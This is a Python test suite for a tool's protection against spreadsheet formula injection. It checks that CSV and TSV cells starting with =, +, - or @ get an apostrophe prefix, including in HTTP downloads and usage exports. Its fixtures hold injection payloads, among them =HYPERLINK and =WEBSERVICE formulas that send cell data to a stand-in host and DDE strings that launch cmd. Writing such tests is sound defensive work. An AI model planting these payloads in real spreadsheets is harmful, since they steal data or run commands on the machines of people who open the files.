"""A table Ask hands out can be opened in a spreadsheet without running anything.

A spreadsheet runs a cell that starts with = (or +, -, @) as a formula. The cells of a table
a code run made come from the data and from code a model wrote, so whoever can put text into
either can make a cell start that way; opened in a spreadsheet, such a cell can send what is
in the sheet to another computer. Ask marks every such cell as text (an apostrophe before
it) in each table file it hands out: a code run's .csv and .tsv, and the usage figures.

  [cell]   which cells are marked, and which are left as they are (numbers, "no number");
  [file]   whole files, read back with Python's own reader: no cell that would run is left,
           no other cell is changed, nothing else of the file is touched; odd files too;
  [speed]  marking takes time that grows with the file and no faster, the largest file a
           run may keep included;
  [kept]   the marked copy is made once, when a run's files are kept, and a download reads
           it: the web server marks nothing then;
  [served] over HTTP, as the page downloads it; the kept file itself is left as it was;
  [usage]  the usage figures' download.

    .venv/bin/python tests/table_cells.py

Exit code 0 means every check held.
"""

import csv
import http.client
import io
import os
import random
import shutil
import sys
import tempfile
import threading
import time
from pathlib import Path

ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
STATE = Path(tempfile.mkdtemp(prefix="table-cells-"))
os.environ["CHIRON_MCP_STATE_DIR"] = str(STATE)
os.environ["CHIRON_MCP_USAGE_DB"] = str(STATE / "usage.sqlite")
os.environ.setdefault("CHIRON_MCP_CALL_LOG", "0")

from chiron_mcp import cells as C  # noqa: E402

fails: list[str] = []


def check(name: str, ok: bool, detail="") -> None:
    print(f"{'PASS' if ok else 'FAIL'}  {name}  {str(detail)[:300 if ok else 1500]}", flush=True)
    if not ok:
        fails.append(name)


RUNS = ["=1+1", "=HYPERLINK(\"http://elsewhere.example/?\"&A1,\"open\")", "=cmd|' /C calc'!A0", "@SUM(A1:A9)", "+SUM(A1)", "-2+3", "-cmd|x!A1",
        "+1 513 555 0100", "-A1", "\t=1+1", "\r=1+1", "=", "@", "+a", "-a", "-1+1", "+-1", "--1", "=WEBSERVICE(\"http://elsewhere.example/\"&B2)",
        "-1,200+A1", "+1e5e5", "-inf+1", "-NA()"]
STAYS = ["", "a", "1", "-1", "+1", "-12.5", "+3.25", "-1,200", "1e-5", "-1e-5", "+2E+10", "-5%", "-.5", "-5.", "-inf", "+Inf", "-Infinity", "NA", "-NA",
         "nan", "-NaN", "-", "--", "+", " - ", "- -", "n/a", "-N/A", "a=1", " =1+1", "'=1+1", "1-2", "x@y", "2026-12-17", "(=1)", "é=1", "0", "-0"]


def cells() -> None:
    tag = "[cell]"
    wrong = [c for c in RUNS if not C.runs_as_formula(c)]
    check(f"{tag} a cell a spreadsheet would run is known as one ({len(RUNS)} kinds: =, @, + and - with more than a number, a tab or a return first)",
          not wrong, wrong)
    wrong = [c for c in STAYS if C.runs_as_formula(c)]
    check(f"{tag} a number stays a number and words stay words ({len(STAYS)} kinds: -12.5, +3, -1,200, 1e-5, -5%, -inf, NA, a lone dash)", not wrong, wrong)
    check(f"{tag} marking a cell puts an apostrophe before it, once", all(C.safe_cell(c) == "'" + c and C.safe_cell(C.safe_cell(c)) == "'" + c for c in RUNS)
          and all(C.safe_cell(c) == c for c in STAYS))
    check(f"{tag} what is not text is left alone (a number, nothing)", C.safe_cell(-5) == -5 and C.safe_cell(None) is None and C.safe_cell(1.5) == 1.5)


def files() -> None:
    tag = "[file]"
    known = {
        b"a,b\n1,2\n": b"a,b\n1,2\n",
        b"name,value\n=1+1,-5\n": b"name,value\n'=1+1,-5\n",
        b'x\n"=HYPERLINK(""http://e"",""c"")"\n': b'x\n"\'=HYPERLINK(""http://e"",""c"")"\n',
        b"a;=cmd|' /C calc'!A0\n": b"a;'=cmd|' /C calc'!A0\n",
        b"-1,+2.5,-1e-5,-5%,-inf,NA,-,--,+,-NA\n": b"-1,+2.5,-1e-5,-5%,-inf,NA,-,--,+,-NA\n",
        b"-2+3,+SUM(A1),-cmd,@SUM(1)\n": b"'-2+3,'+SUM(A1),'-cmd,'@SUM(1)\n",
        b"\xef\xbb\xbf=1\n": b"\xef\xbb\xbf'=1\n",
        b"a,\"b\nc\",=x\r\n=y": b"a,\"b\nc\",'=x\r\n'=y",
        b'"a,=b",=c': b'"a,=b",\'=c',
        b",,,=1,,": b",,,'=1,,",
        b'"=1"': b'"\'=1"',
    }
    wrong = [(src, C.safe_table(src, ".csv")) for src, want in known.items() if C.safe_table(src, ".csv") != want]
    check(f"{tag} cells that would run are marked wherever they are: first in the file, after a comma, a semicolon or a line break, in quotes, "
          "after a byte-order mark", not wrong, wrong[:3])
    check(f"{tag} a tab splits cells in a .tsv and is part of a cell in a .csv", C.safe_table(b"a\t=1\tb\n-x\t-3\n", ".tsv") == b"a\t'=1\tb\n'-x\t-3\n"
          and C.safe_table(b"a\t=1\n", ".csv") == b"a\t=1\n" and C.safe_table(b"a,=1\n", ".tsv") == b"a,=1\n")
    odd = [b"", b"\xff\xfe=1,\x00\x80", b'"unclosed,=1\n=2', b"\x00" * 50, bytes(range(256)), b'"' * 9, b"\r\r\r", b"\xef\xbb\xbf", b"\xef\xbb"]
    done = []
    for blob in odd:
        try:
            done.append(C.safe_table(blob, ".csv"))
        except Exception as exc:  # noqa: BLE001
            done.append(exc)
    check(f"{tag} a file that is not a table, or not text at all, never stops it: it comes back, its bytes kept ({len(odd)} odd files)",
          all(isinstance(d, bytes) for d in done) and done[0] == b"" and done[3] == b"\x00" * 50 and done[5] == b'"' * 9
          and done[1].replace(b"'", b"") == odd[1], [d if isinstance(d, Exception) else len(d) for d in done])
    twice = [src for src in list(known) + odd if C.safe_table(C.safe_table(src, ".csv"), ".csv") != C.safe_table(src, ".csv")]
    check(f"{tag} marking a file twice changes nothing more", not twice, twice[:2])
    random.seed(20261217)
    for delim, ext in ((",", ".csv"), (";", ".csv"), ("\t", ".tsv")):
        alphabet = ["=", "+", "-", "@", "a", "1", delim, '"', '""', "\n", "\r\n", " ", "(", ".", "e", "%"] + (["\t"] if delim != "\t" else [","])
        wrong, tried = [], 0
        for _ in range(40000):
            src = "".join(random.choice(alphabet) for _ in range(random.randint(0, 16)))
            out = C.safe_table(src.encode(), ext).decode()
            try:
                before = [c for row in csv.reader(io.StringIO(src, newline=""), strict=True, delimiter=delim) for c in row]
                after = [c for row in csv.reader(io.StringIO(out, newline=""), strict=True, delimiter=delim) for c in row]
            except csv.Error:
                continue
            tried += 1
            if len(after) != len(before) or not all((a == b and not C.runs_as_formula(b)) or (a == "'" + b and C.runs_as_formula(b))
                                                    for a, b in zip(after, before)):
                wrong.append((src, out))
        check(f"{tag} cells split by {delim!r}: of {tried:,} random files read back with Python's own reader, none has a cell left that would run, "
              "or any other cell changed", tried > 20000 and not wrong, wrong[:3])


def speed() -> None:
    tag = "[speed]"
    from chiron_mcp import runner

    def took(unit: bytes, size: int) -> float:
        blob = unit * (size // len(unit))
        t = time.perf_counter()
        C.safe_table(blob, ".csv")
        return time.perf_counter() - t

    slowest = (0.0, b"")
    for unit in (b"=", b",", b'"', b'""', b"-", b"a,", b'"=', b"\n", b"a", b'"a', b"-1,", b'"",', b"=,", b"-a;", b'"=",'):
        t = took(unit, runner.FILE_MAX)
        if t > slowest[0]:
            slowest = (t, unit)
    # How long that is depends on the machine (a small server takes about three times a
    # laptop's time); that it grows with the file and no faster does not. A table is marked
    # once, when its run's files are kept, so this is never spent by the web server.
    quarter = min(took(slowest[1], runner.FILE_MAX // 4) for _ in range(2))
    check(f"{tag} the largest file a run may keep ({runner.FILE_MAX // (1024 * 1024)} MB), made of whatever is slowest to read, takes no more than "
          "its share of time: four times the file, about four times the time",
          slowest[0] <= 6 * quarter + 0.2, f"slowest: {slowest[0]:.1f} s for runs of {slowest[1]!r}; a quarter of it: {quarter:.1f} s")
    check(f"{tag} and well under a minute on any machine", slowest[0] < 30, f"{slowest[0]:.1f} s")
    t = time.perf_counter()
    C.safe_table(("patient,value,date\n" + "\n".join(f"{i},-{i}.5,2026-01-{i % 28 + 1:02d}" for i in range(500))).encode(), ".csv")
    check(f"{tag} an ordinary table of 500 rows in a few thousandths of a second", time.perf_counter() - t < 0.05, f"{time.perf_counter() - t:.4f} s")


def served() -> None:
    tag = "[served]"
    from http.server import ThreadingHTTPServer

    from chiron_mcp import webapp as W

    tid, trace_id, key = "t-" + "a" * 8, "b" * 32, "c" * 32
    d = W._trace_root() / tid / f"code-{key}"
    d.mkdir(parents=True)
    raw_csv = b'patient,note,value\n1,"=HYPERLINK(""http://elsewhere.example/?""&A2,""open"")",-5\n2,+SUM(C2:C9),=1+1\n3,plain,-12.5\n'
    raw_tsv = b"patient\tnote\n1\t=cmd|' /C calc'!A0\n2\t-3\n"
    (d / "r1-out.csv").write_bytes(raw_csv)
    (d / "r1-out.tsv").write_bytes(raw_tsv)
    (d / "r1-notes.txt").write_bytes(b"=1+1\nnot a table\n")
    (d / "r1-data.json").write_bytes(b'{"a": "=1+1"}')
    data = {"id": trace_id, "user": "dana", "thread": tid, "code_dir": f"code-{key}"}
    W._code_answer = lambda t, who: data if (t == trace_id and who == "dana") else None
    W.request_identity = lambda cookie: ("dana", False)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), W.Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    def get(path):
        c = http.client.HTTPConnection("127.0.0.1", srv.server_address[1], timeout=10)
        c.request("GET", path, headers={"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors"})
        r = c.getresponse()
        body = r.read()
        c.close()
        return r.status, {k.lower(): v for k, v in r.getheaders()}, body

    q = f"/code-file?trace={trace_id}&name="
    for how, extra in (("downloaded", "&download=1"), ("opened", "")):
        st, h, body = get(q + "r1-out.csv" + extra)
        rows = list(csv.reader(io.StringIO(body.decode(), newline="")))
        check(f"{tag} a run's .csv, {how}: every cell that would run is text now, the numbers are as they were",
              st == 200 and rows[1] == ["1", "'=HYPERLINK(\"http://elsewhere.example/?\"&A2,\"open\")", "-5"] and rows[2] == ["2", "'+SUM(C2:C9)", "'=1+1"]
              and rows[3] == ["3", "plain", "-12.5"], (st, body[:160]))
        check(f"{tag} and it says how long it is now, to the byte", h.get("content-length") == str(len(body)) and len(body) == len(raw_csv) + 3, (h.get("content-length"), len(body)))
    st, h, body = get(q + "r1-out.tsv&download=1")
    check(f"{tag} a run's .tsv the same, by its tabs", st == 200 and body == b"patient\tnote\n1\t'=cmd|' /C calc'!A0\n2\t-3\n", body)
    check(f"{tag} still as a table a browser will never read as anything else, never stored",
          h.get("content-type") == "text/tab-separated-values; charset=utf-8" and h.get("x-content-type-options") == "nosniff"
          and h.get("cache-control") == "no-store" and "sandbox" in h.get("content-security-policy", ""), h)
    st, _, body = get(q + "r1-notes.txt")
    st2, _, body2 = get(q + "r1-data.json")
    check(f"{tag} text and JSON files are not tables and are left as they are", st == 200 and body == b"=1+1\nnot a table\n" and st2 == 200 and body2 == b'{"a": "=1+1"}')
    check(f"{tag} the kept files themselves are as the run wrote them", (d / "r1-out.csv").read_bytes() == raw_csv and (d / "r1-out.tsv").read_bytes() == raw_tsv)
    srv.shutdown()


def kept() -> None:
    """The marked copy: made when a run's files are kept, read by every download after."""
    tag = "[kept]"
    import base64
    from http.server import ThreadingHTTPServer

    from chiron_mcp import coderun
    from chiron_mcp import webapp as W

    tid, trace_id, key = "t-" + "d" * 8, "e" * 32, "f" * 32
    d = W._trace_root() / tid / f"code-{key}"
    raw = b'patient,note,value\n1,=1+1,-5\n2,"+SUM(C2:C9)",-x\n'
    want = b"patient,note,value\n1,'=1+1,-5\n2,\"'+SUM(C2:C9)\",'-x\n"
    calls: list[int] = []
    real = C.safe_table

    def counted(data, ext):
        calls.append(len(data))
        time.sleep(0.05)        # long enough for two downloads at once to meet
        return real(data, ext)

    C.safe_table = counted
    b64 = lambda b: base64.b64encode(b).decode()  # noqa: E731
    os.environ["CHIRON_MCP_CODE_DIR"] = str(d)
    try:
        run_id, files, _ = coderun._keep([{"name": "out.csv", "data": b64(raw)}, {"name": "out.csv.marked1", "data": b64(b"=1+1\n")},
                                          {"name": f"x.marked{C.RULES}", "data": b64(b"=1+1\n")}, {"name": "notes.txt", "data": b64(b"=1+1\n")}])
    finally:
        os.environ.pop("CHIRON_MCP_CODE_DIR", None)
    copy = C.marked_path(d / "r1-out.csv")
    check(f"{tag} when a run's files are kept, its table gets its marked copy beside it, for its reader only",
          run_id == "r1" and copy.name == f"r1-out.csv.marked{C.RULES}" and copy.read_bytes() == want and (copy.stat().st_mode & 0o777) == 0o600
          and len(calls) == 1, (run_id, sorted(x.name for x in d.iterdir()), len(calls)))
    check(f"{tag} the table itself is kept as the run wrote it, and a text file gets no copy",
          (d / "r1-out.csv").read_bytes() == raw and sorted(x.name for x in d.iterdir()) == ["r1-notes.txt", "r1-out.csv", copy.name],
          sorted(x.name for x in d.iterdir()))
    check(f"{tag} a run cannot write a file that is taken for a copy: a file is kept by its ending, and a copy's is none of them",
          [f["name"] for f in files] == ["out.csv", "notes.txt"], [f["name"] for f in files])

    data = {"id": trace_id, "user": "dana", "thread": tid, "code_dir": f"code-{key}"}
    W._code_answer = lambda t, who: data if (t == trace_id and who == "dana") else None
    W.request_identity = lambda cookie: ("dana", False)
    srv = ThreadingHTTPServer(("127.0.0.1", 0), W.Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()

    def get(name):
        c = http.client.HTTPConnection("127.0.0.1", srv.server_address[1], timeout=20)
        c.request("GET", f"/code-file?trace={trace_id}&name={name}&download=1",
                  headers={"Sec-Fetch-Site": "same-origin", "Sec-Fetch-Dest": "empty", "Sec-Fetch-Mode": "cors"})
        r = c.getresponse()
        body = r.read()
        c.close()
        return r.status, body

    del calls[:]
    got = [get("r1-out.csv") for _ in range(3)]
    check(f"{tag} a download is that copy, read from the disk: the web server marks nothing (3 downloads, no marking)",
          all(g == (200, want) for g in got) and not calls, (got[0], len(calls)))
    st, _body = get(copy.name)
    check(f"{tag} the copy cannot be asked for by its own name", st == 404, st)

    # a table kept before copies were made (or under older rules): marked at its first download, once
    old = d / "r2-old.csv"
    old.write_bytes(b"a,b\n=1,2\n")
    (d / f"r2-old.csv.marked{C.RULES - 1}").write_bytes(b"a,b\n=1,2\n")     # a copy under older rules: not marked as today's are
    del calls[:]
    out: list = []
    threads = [threading.Thread(target=lambda: out.append(get("r2-old.csv"))) for _ in range(6)]
    for t in threads:
        t.start()
    for t in threads:
        t.join()
    check(f"{tag} a table kept without a copy gets one at its first download, made once even when six downloads come at the same moment",
          len(out) == 6 and all(g == (200, b"a,b\n'=1,2\n") for g in out) and len(calls) == 1
          and C.marked_path(old).read_bytes() == b"a,b\n'=1,2\n", (out[:1], len(calls)))
    check(f"{tag} and a copy made under older rules is not used", get("r2-old.csv") == (200, b"a,b\n'=1,2\n") and len(calls) == 1, len(calls))
    # the table written again after its copy: the copy is made again
    old.write_bytes(b"a,b\n@x,2\n")
    later = time.time() + 5
    os.utime(old, (later, later))
    del calls[:]
    check(f"{tag} a table written again after its copy gets a new one", get("r2-old.csv") == (200, b"a,b\n'@x,2\n") and len(calls) == 1, len(calls))
    # no room to write the copy: the download still gets the marked table
    locked = d / "r3-nocopy.tsv"
    locked.write_bytes(b"a\tb\n=1\t2\n")
    C.marked_path(locked).mkdir()                                              # a folder where the copy would go: it cannot be written
    check(f"{tag} when the copy cannot be written, the download is marked all the same", get("r3-nocopy.tsv") == (200, b"a\tb\n'=1\t2\n"))
    C.safe_table = real
    srv.shutdown()


def usage_file() -> None:
    tag = "[usage]"
    from chiron_mcp import usage as U

    src = (ROOT / "chiron_mcp" / "usage.py").read_text()
    check(f"{tag} every cell of the usage figures' download goes through the same marking", "w.writerow([cells.safe_cell(r.get(c)) for c in COLUMNS])" in src)
    real_rows = U.rows
    U.rows = lambda **scope: [dict.fromkeys(U.COLUMNS, None) | {"id": 1, "user": "=cmd|' /C calc'!A0", "dataset": "+SUM(A1)", "thread": "@x",
                                                               "model": "-1+1", "cost_usd": -0.5, "turn": 3, "status": "ok"}]
    try:
        text = U.csv_text(since=None, until=None, user=None, dataset=None)
    finally:
        U.rows = real_rows
    row = dict(zip(U.COLUMNS, list(csv.reader(io.StringIO(text, newline="")))[1]))
    check(f"{tag} a name, dataset, conversation or model that starts like a formula comes out as text; figures stay figures",
          row["user"] == "'=cmd|' /C calc'!A0" and row["dataset"] == "'+SUM(A1)" and row["thread"] == "'@x" and row["model"] == "'-1+1"
          and row["cost_usd"] == "-0.5" and row["turn"] == "3" and row["status"] == "ok", row)


try:
    cells()
    files()
    speed()
    kept()
    served()
    usage_file()
except Exception as exc:  # noqa: BLE001
    import traceback

    traceback.print_exc()
    check("the suite ran to its end", False, f"{type(exc).__name__}: {exc}")
finally:
    shutil.rmtree(STATE, ignore_errors=True)

print(f"\n{'ALL PASS' if not fails else str(len(fails)) + ' FAILED: ' + ', '.join(fails)}")
sys.exit(1 if fails else 0)
